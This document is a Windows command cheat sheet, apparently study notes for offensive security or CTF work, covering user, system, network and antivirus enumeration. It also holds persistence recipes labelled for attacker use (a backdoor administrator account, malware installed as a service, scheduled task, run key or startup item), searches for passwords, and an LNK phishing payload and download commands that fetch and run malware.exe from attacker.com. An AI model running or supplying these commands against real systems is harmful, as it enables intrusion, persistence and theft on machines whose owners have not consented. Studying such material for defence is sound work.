# CMD & Discovery Commands Reference

## User & Group Enumeration

```cmd
whoami                          # Current logged-in user
whoami /priv                    # User privileges
net user                        # List all local users
net user [username]             # Details of specific user
net localgroup                  # List all local groups
net localgroup Administrators   # List members of Administrators
net localgroup "Remote Desktop Users"  # List RDP users
query user                      # Query logged-in users
```

## System Discovery

```cmd
systeminfo                      # Complete system information
tasklist /v                     # Running processes with details
wmic product get name,version   # Installed software
wmic service list brief         # List services
Get-WmiObject win32_bios        # BIOS information
```

## Network Discovery

```cmd
ipconfig                        # Basic network config
ipconfig /all                   # Full network config
netstat -ano                    # Active connections with PIDs
netstat -ano | findstr LISTENING  # Listening ports
arp -a                          # ARP cache
route print                     # Routing table
ipconfig /displaydns            # DNS cache
```

## Antivirus & Security Discovery

```powershell
# Check for antivirus
Get-WmiObject -Namespace "root\SecurityCenter2" -Query "SELECT * FROM AntivirusProduct"

# Check Windows Defender
Get-MpPreference
Get-Service WinDefend
```

## File Discovery

```cmd
dir <folder>                    # List files
dir /s *.pdf                    # Find all PDFs recursively
dir /s /b *.docx                # Find all DOCX files
findstr /R "password" *.txt     # Search for "password" in files
```

## Persistence Commands (Attacker Usage)

### Create Backdoor User
```cmd
net user "mr.backup" "P@ssw0rd123!" /add
net localgroup Administrators "mr.backup" /add
```

### Create Service
```cmd
sc create "BadService" binpath= "C:\malware.exe" start= auto
net start "BadService"
sc query "BadService"
```

### Create Scheduled Task
```cmd
schtasks /create /tn "BadTask" /tr "C:\malware.exe" /sc onstart /ru System
schtasks /query /tn "BadTask"
schtasks /delete /tn "BadTask" /f
```

### Add Registry Run Key
```cmd
reg add "HKCU\Software\Microsoft\Windows\CurrentVersion\Run" /v BadKey /t REG_SZ /d "C:\malware.exe"
reg query "HKCU\Software\Microsoft\Windows\CurrentVersion\Run"
```

### Copy to Startup Folder
```cmd
copy C:\malware.exe "%APPDATA%\Microsoft\Windows\Start Menu\Programs\Startup\"
```

## Data Collection Commands

```cmd
type secrets.txt                # Read file
type secrets.txt | findstr password  # Search in file
7z a archive.zip folder\        # Compress files
compress-archive -Path C:\Temp -DestinationPath C:\Temp.zip  # PowerShell compress
```

## LNK Phishing Payload

```powershell
# PowerShell command hidden in LNK shortcut "Target" field
powershell.exe -c (New-Object System.Net.WebClient).DownloadFile('http://attacker.com/malware.exe','C:\Windows\Temp\a.exe'); Start-Process C:\Windows\Temp\a.exe
```

## Tool Transfer Commands

```cmd
# Download via certutil
certutil.exe -urlcache -f http://attacker.com/malware.exe malware.exe

# Download via curl (Windows 10+)
curl.exe http://attacker.com/malware.exe -o malware.exe

# Download via PowerShell
powershell -c "Invoke-WebRequest -Uri 'http://attacker.com/malware.exe' -OutFile 'malware.exe'"
```

